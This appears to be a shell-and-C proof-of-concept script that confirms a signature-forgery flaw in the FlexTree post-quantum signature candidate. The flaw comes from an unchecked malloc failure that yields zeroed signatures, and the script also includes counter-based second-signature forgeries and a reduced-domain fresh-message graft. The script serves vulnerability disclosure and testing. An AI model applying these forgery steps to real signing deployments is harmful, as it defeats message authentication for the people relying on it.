#!/bin/sh
# sign-11-13 (#583): Across all 16/16 submitted FlexTree trees (Reference and
# Optimized across Flextree-160f/s, -256f/s, -384f/s, -512f/s), candidate-owned
# malloc() failure in pors_build_tree() causes pors_fp_sign() to zero the PORS
# signature and PORS root (0^SPX_N) without returning an error, so sig_sign()
# authenticates 0^SPX_N under the layer-0 WOTS+C + hypertree and returns 0:
#   - Raw unedited OOM signatures already verify (sig_verify == 0) whenever
#     auth_len(R, m, ctr=0) > SPX_PORS_FP_MAX_AUTH_NODES.
#   - True ctr offset is sn[SPX_N .. SPX_N + 3] (correcting #583's offset):
#     setting ctr = 0xFFFFFFFF hits pors_fp_pk_from_sig()'s UINT32_MAX shortcut
#     to 0^SPX_N unconditionally, yielding O(1) second valid signatures when
#     the paired raw OOM signature also verifies (breaking SUF-CMA / sEUF-CMA).
#     A separate analytical ideal-XOF leaf-collision route gives expected
#     2^{SPX_FULL_HEIGHT} = 2^{64..68} offline hashes per target fresh message
#     (< 2^80 across all 8 parameter sets); only a reduced 12-bit domain is
#     executed live, so that full-height cost remains a Lead, not a live break.
set -eu

ROOT="$(CDPATH= cd -- "$(dirname -- "$0")/.." && pwd)"
cd "${NGCC_ROOT:-$ROOT}" || exit 2

ID="sign-11-13"
CC="${CC:-gcc}"
command -v "$CC" >/dev/null 2>&1 || { echo "SKIP $ID: $CC not found"; exit 77; }

TMPDIR="${TMPDIR:-/tmp}"
WORK="$(mktemp -d "$TMPDIR/ngcc_sign11_13.XXXXXX")" || exit 2
trap 'rm -rf -- "$WORK"' EXIT HUP INT TERM

ln -s "$PWD/sign-11/Implementations" "$WORK/impl"

# 1. Source & analytical cost audit across all 16/16 submitted trees
tree_cnt=0
for tree in Reference_Implementation Optimized_Implementation; do
    for spec in \
        "Flextree-160f:67" \
        "Flextree-160s:67" \
        "Flextree-256f:68" \
        "Flextree-256s:67" \
        "Flextree-384f:64" \
        "Flextree-384s:67" \
        "Flextree-512f:66" \
        "Flextree-512s:66"; do
        name="${spec%%:*}"
        exp_h="${spec#*:}"
        lcase="$(printf '%s' "$name" | tr 'A-Z' 'a-z')"
        pf="$WORK/impl/$tree/$name/pors_fp.c"
        ph="$WORK/impl/$tree/$name/params/params-$lcase.h"
        [ -f "$pf" ] && [ -f "$ph" ] || { echo "NOT CONFIRMED $ID: missing $pf or $ph"; exit 1; }
        grep -q 'tree = (unsigned char \*)malloc(total_nodes \* (size_t)SPX_N);' "$pf" ||
            { echo "NOT CONFIRMED $ID: $pf lacks candidate malloc in pors_build_tree"; exit 1; }
        grep -q 'memset(sig, 0, SPX_PORS_FP_BYTES);' "$pf" ||
            { echo "NOT CONFIRMED $ID: $pf lacks pors_fp_sign zero fallback"; exit 1; }
        grep -q 'ctr == UINT32_MAX' "$pf" ||
            { echo "NOT CONFIRMED $ID: $pf lacks ctr == UINT32_MAX shortcut"; exit 1; }
        grep -Eq "^#define[[:space:]]+SPX_FULL_HEIGHT[[:space:]]+$exp_h([[:space:]]|\$)" "$ph" ||
            { echo "NOT CONFIRMED $ID: $ph SPX_FULL_HEIGHT != $exp_h"; exit 1; }
        [ "$exp_h" -lt 80 ] || { echo "NOT CONFIRMED $ID: $exp_h >= 80"; exit 1; }
        tree_cnt=$((tree_cnt + 1))
    done
done
[ "$tree_cnt" -eq 16 ] || { echo "NOT CONFIRMED $ID: audited $tree_cnt != 16 trees"; exit 1; }
echo "[1] Source & parameter audit: 16/16 Reference and Optimized FlexTree trees contain candidate-owned pors_build_tree() malloc OOM -> 0^SPX_N signing and ctr == UINT32_MAX shortcut; SPX_FULL_HEIGHT in {64 (384f), 66 (512f/512s), 67 (160f/160s/256s/384s), 68 (256f)} (< 2^80 on all 8 sets)"

# 2. Live runtime C witness (raw OOM sig verify, O(1) SUF-CMA forgery at sn[SPX_N..SPX_N+3],
#    and reduced-height 12-bit fresh-message EUF-CMA leaf-grinding graft with unfaulted negative control)
cat <<'EOF' > "$WORK/driver.c"
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "drng.h"
#include "params.h"
#include "context.h"
#include "SIG_AlgorithmInstance.h"

DRNG_ctx drng_algorithm;

void *__real_malloc(size_t sz);
int __real_hash_message(unsigned char *digest, uint64_t *tree, uint32_t *leaf_idx,
                        const unsigned char *R, const unsigned char *pk,
                        const unsigned char *m, unsigned long long mlen,
                        const spx_ctx *ctx);

static int g_fail_pors_tree_malloc = 0;
static size_t g_failed_sz = 0;
static int g_oom_fired = 0;
static int g_reduced_leaf_mode = 0; /* 0 = unmodified full 67-bit height; 1 = 12-bit reduced leaf domain */

void *__wrap_malloc(size_t sz) {
    /* pors_build_tree allocates total_nodes * SPX_N (>= 188,820 B at 160f), far larger than drng/auxfunc/hash_message */
    if (g_fail_pors_tree_malloc && !g_oom_fired && sz >= 100000u) {
        g_oom_fired = 1;
        g_failed_sz = sz;
        return NULL;
    }
    return __real_malloc(sz);
}

int __wrap_hash_message(unsigned char *digest, uint64_t *tree, uint32_t *leaf_idx,
                        const unsigned char *R, const unsigned char *pk,
                        const unsigned char *m, unsigned long long mlen,
                        const spx_ctx *ctx) {
    int rc = __real_hash_message(digest, tree, leaf_idx, R, pk, m, mlen, ctx);
    if (g_reduced_leaf_mode) {
        /* Keep low 8 bits of tree and low 4 bits of leaf_idx (12-bit leaf address space = 4,096 leaves) */
        *tree &= 0xFFULL;
        *leaf_idx &= 0x0FU;
    }
    return rc;
}

int main(int argc, char **argv) {
    const char *label = (argc > 1) ? argv[1] : "Flextree-160f";
    unsigned char seed[48];
    for (int i = 0; i < 48; i++) seed[i] = (unsigned char)(0x19u + (unsigned)i * 13u);
    if (init_random_number(&drng_algorithm, seed, sizeof(seed)) != 0) return 2;

    unsigned long long pk_cap = sig_get_pk_len_bytes();
    unsigned long long sk_cap = sig_get_sk_len_bytes();
    unsigned long long sn_cap = sig_get_sn_len_bytes();

    unsigned char *pk = __real_malloc((size_t)pk_cap);
    unsigned char *sk = __real_malloc((size_t)sk_cap);
    unsigned char *sn_hon = __real_malloc((size_t)sn_cap);
    unsigned char *sn_oom = __real_malloc((size_t)sn_cap);
    unsigned char *sn_suf = __real_malloc((size_t)sn_cap);
    unsigned char *sn_euf = __real_malloc((size_t)sn_cap);
    if (!pk || !sk || !sn_hon || !sn_oom || !sn_suf || !sn_euf) return 2;

    unsigned long long pkl = 0, skl = 0, snl = 0;
    g_reduced_leaf_mode = 0;
    g_fail_pors_tree_malloc = 0;

    if (sig_keygen(pk, &pkl, sk, &skl) != 0) return 1;

    const unsigned char msg1[] = "Victim signed message under full 67-bit FlexTree";
    const unsigned char msg2[] = "Attacker fresh message never signed by victim!";

    /* Control: unfaulted sign & verify */
    if (sig_sign(sk, skl, (unsigned char *)msg1, sizeof(msg1) - 1, sn_hon, &snl) != 0) return 1;
    if (sig_verify(pk, pkl, sn_hon, snl, (unsigned char *)msg1, sizeof(msg1) - 1) != 0) return 1;
    if (sig_verify(pk, pkl, sn_hon, snl, (unsigned char *)msg2, sizeof(msg2) - 1) == 0) return 1;

    /* Part A (unmodified full 67-bit verifier): 5 OOM signing trials + O(1) SUF-CMA forgery at sn[SPX_N..SPX_N+3] */
    int raw_ok = 0, suf_ok = 0;
    for (int t = 0; t < 5; t++) {
        unsigned char m_trial[64];
        memcpy(m_trial, msg1, sizeof(msg1) - 1);
        m_trial[sizeof(msg1) - 1] = (unsigned char)('A' + t);

        g_oom_fired = 0; g_failed_sz = 0; g_fail_pors_tree_malloc = 1;
        int rcs = sig_sign(sk, skl, m_trial, sizeof(msg1), sn_oom, &snl);
        g_fail_pors_tree_malloc = 0;
        if (!g_oom_fired || g_failed_sz != 188820u || rcs != 0) {
            fprintf(stderr, "OOM did not fire cleanly (%s): fired=%d sz=%zu rcs=%d\n",
                    label, g_oom_fired, g_failed_sz, rcs);
            return 1;
        }
        /* Raw OOM signature has sn[SPX_N..SPX_N+3] == 0 and verifies as-is when auth_len > MAX.
         * Pair each mutation with its own raw result: a mutation that verifies when the raw
         * signature does not is a first valid signature, not an SUF-CMA second signature. */
        int raw_valid = (sig_verify(pk, pkl, sn_oom, snl, m_trial, sizeof(msg1)) == 0);
        if (raw_valid) {
            raw_ok++;
        }

        /* O(1) SUF-CMA forgery: set true ctr at sn[SPX_N..SPX_N+3] = 0xFFFFFFFF and perturb PORS body */
        memcpy(sn_suf, sn_oom, (size_t)snl);
        memset(sn_suf + SPX_N, 0xFF, 4);
        sn_suf[SPX_N + 4] ^= 0xA5u;
        if (raw_valid && memcmp(sn_suf, sn_oom, (size_t)snl) != 0 &&
            sig_verify(pk, pkl, sn_suf, snl, m_trial, sizeof(msg1)) == 0) {
            suf_ok++;
        }
    }
    if (raw_ok != 5 || suf_ok != 5) {
        fprintf(stderr, "unexpected paired raw_ok=%d/5 suf_ok=%d/5\n", raw_ok, suf_ok);
        return 1;
    }

    /* Non-colliding R' on full 67-bit height must reject on fresh message msg2 */
    memcpy(sn_euf, sn_oom, (size_t)snl);
    memset(sn_euf + SPX_N, 0xFF, 4);
    if (sig_verify(pk, pkl, sn_euf, snl, (unsigned char *)msg2, sizeof(msg2) - 1) == 0) return 1;

    /* Part B: End-to-end fresh-message EUF-CMA leaf-collision graft on 12-bit reduced leaf domain
     * (4,096 leaves, using only public pk + 1 OOM signature on msg1, with an unfaulted negative control) */
    g_reduced_leaf_mode = 1;
    g_fail_pors_tree_malloc = 0;
    if (sig_sign(sk, skl, (unsigned char *)msg1, sizeof(msg1) - 1, sn_hon, &snl) != 0) return 1;

    g_oom_fired = 0; g_fail_pors_tree_malloc = 1;
    if (sig_sign(sk, skl, (unsigned char *)msg1, sizeof(msg1) - 1, sn_oom, &snl) != 0 || !g_oom_fired) return 1;
    g_fail_pors_tree_malloc = 0;

    spx_ctx pub_ctx;
    memcpy(pub_ctx.pub_seed, pk, SPX_N);
    unsigned char dgst[SPX_PORS_FP_MSG_BYTES];
    uint64_t target_tree = 0, cand_tree = 0;
    uint32_t target_leaf = 0, cand_leaf = 0;
    __wrap_hash_message(dgst, &target_tree, &target_leaf, sn_oom, pk,
                        (const unsigned char *)msg1, sizeof(msg1) - 1, &pub_ctx);

    unsigned char R_cand[SPX_N];
    memset(R_cand, 0, sizeof(R_cand));
    uint32_t trials = 0;
    int found = 0;
    for (trials = 1; trials <= 65536u; trials++) {
        R_cand[0] = (unsigned char)(trials & 0xFFu);
        R_cand[1] = (unsigned char)((trials >> 8) & 0xFFu);
        R_cand[2] = (unsigned char)((trials >> 16) & 0xFFu);
        __wrap_hash_message(dgst, &cand_tree, &cand_leaf, R_cand, pk,
                            (const unsigned char *)msg2, sizeof(msg2) - 1, &pub_ctx);
        if (cand_tree == target_tree && cand_leaf == target_leaf) {
            found = 1;
            break;
        }
    }
    if (!found) return 1;

    memcpy(sn_euf, sn_oom, (size_t)snl);
    memcpy(sn_euf, R_cand, SPX_N);
    memset(sn_euf + SPX_N, 0xFF, 4);
    int v_euf_oom = sig_verify(pk, pkl, sn_euf, snl, (unsigned char *)msg2, sizeof(msg2) - 1);

    /* Negative control: grafting onto an UNFAULTED signature at a colliding leaf must still reject (-1) */
    uint64_t hon_tree = 0; uint32_t hon_leaf = 0;
    __wrap_hash_message(dgst, &hon_tree, &hon_leaf, sn_hon, pk,
                        (const unsigned char *)msg1, sizeof(msg1) - 1, &pub_ctx);
    int found_hon = 0;
    for (uint32_t t = 1; t <= 65536u; t++) {
        R_cand[0] = (unsigned char)(t & 0xFFu);
        R_cand[1] = (unsigned char)((t >> 8) & 0xFFu);
        R_cand[2] = (unsigned char)((t >> 16) & 0xFFu);
        __wrap_hash_message(dgst, &cand_tree, &cand_leaf, R_cand, pk,
                            (const unsigned char *)msg2, sizeof(msg2) - 1, &pub_ctx);
        if (cand_tree == hon_tree && cand_leaf == hon_leaf) { found_hon = 1; break; }
    }
    if (!found_hon) return 1;
    memcpy(sn_suf, sn_hon, (size_t)snl);
    memcpy(sn_suf, R_cand, SPX_N);
    memset(sn_suf + SPX_N, 0xFF, 4);
    int v_euf_hon_ctrl = sig_verify(pk, pkl, sn_suf, snl, (unsigned char *)msg2, sizeof(msg2) - 1);

    if (v_euf_oom != 0 || v_euf_hon_ctrl == 0) {
        fprintf(stderr, "fresh-msg graft check failed: oom_verify=%d hon_ctrl_verify=%d\n",
                v_euf_oom, v_euf_hon_ctrl);
        return 1;
    }

    printf("[runtime] %s: pors_malloc_sz=%zu | raw_oom_verify=%d/5 | O(1)_SUF_CMA_ctr_FFFFFFFF=%d/5 | fresh_msg_12bit_graft=(trials=%u,verify=%d,unfaulted_ctrl=%d)\n",
           label, g_failed_sz, raw_ok, suf_ok, trials, v_euf_oom, v_euf_hon_ctrl);

    free(pk); free(sk); free(sn_hon); free(sn_oom); free(sn_suf); free(sn_euf);
    return 0;
}
EOF

RDIR="$WORK/impl/Reference_Implementation/Flextree-160f"
"$CC" -O2 -std=c99 -I"$RDIR" "$WORK/driver.c" \
    "$RDIR/address.c" "$RDIR/auxfunc.c" "$RDIR/counters.c" "$RDIR/drng.c" \
    "$RDIR/hash_sm3.c" "$RDIR/merkle.c" "$RDIR/pors_fp.c" "$RDIR/randombytes.c" \
    "$RDIR/SIG_AlgorithmInstance.c" "$RDIR/sign.c" "$RDIR/thash_sm3_simple.c" \
    "$RDIR/utils.c" "$RDIR/utilsx1.c" "$RDIR/wots.c" "$RDIR/wotsx1.c" \
    -Wl,--wrap=malloc,--wrap=hash_message \
    -o "$WORK/test_ref"
"$WORK/test_ref" "Reference/Flextree-160f"

if [ -f /proc/cpuinfo ] && grep -q '\bavx2\b' /proc/cpuinfo; then
    ODIR="$WORK/impl/Optimized_Implementation/Flextree-160f"
    "$CC" -O3 -std=c99 -mavx2 -DPARAMS=flextree-160f \
        -DSPX_ENABLE_X8_WOTS -DSPX_ENABLE_X8_PORS \
        -I"$ODIR" "$WORK/driver.c" \
        "$ODIR/address.c" "$ODIR/auxfunc.c" "$ODIR/counters.c" "$ODIR/drng.c" \
        "$ODIR/hash_sm3.c" "$ODIR/hash_sm3x8.c" "$ODIR/merkle.c" "$ODIR/pors_fp.c" \
        "$ODIR/randombytes.c" "$ODIR/SIG_AlgorithmInstance.c" "$ODIR/sign.c" \
        "$ODIR/sm3x8.c" "$ODIR/thash_sm3_simple.c" "$ODIR/thash_sm3_simplex8.c" \
        "$ODIR/utils.c" "$ODIR/utils_avx2.c" "$ODIR/utilsx1.c" "$ODIR/wots.c" "$ODIR/wotsx1.c" \
        -Wl,--wrap=malloc,--wrap=hash_message \
        -o "$WORK/test_opt"
    "$WORK/test_opt" "Optimized-AVX2/Flextree-160f"
else
    echo "[runtime] Optimized-AVX2 skipped: host CPU lacks avx2"
fi

echo "CONFIRMED $ID: candidate-owned pors_build_tree() malloc OOM signs 0^SPX_N across 16/16 trees; paired raw-OOM and O(1) second-signature SUF-CMA checks pass. LEAD: ideal-XOF expected 2^{64..68} fresh-message leaf-collision cost per target message; live graft is reduced to 12 bits, not full height"
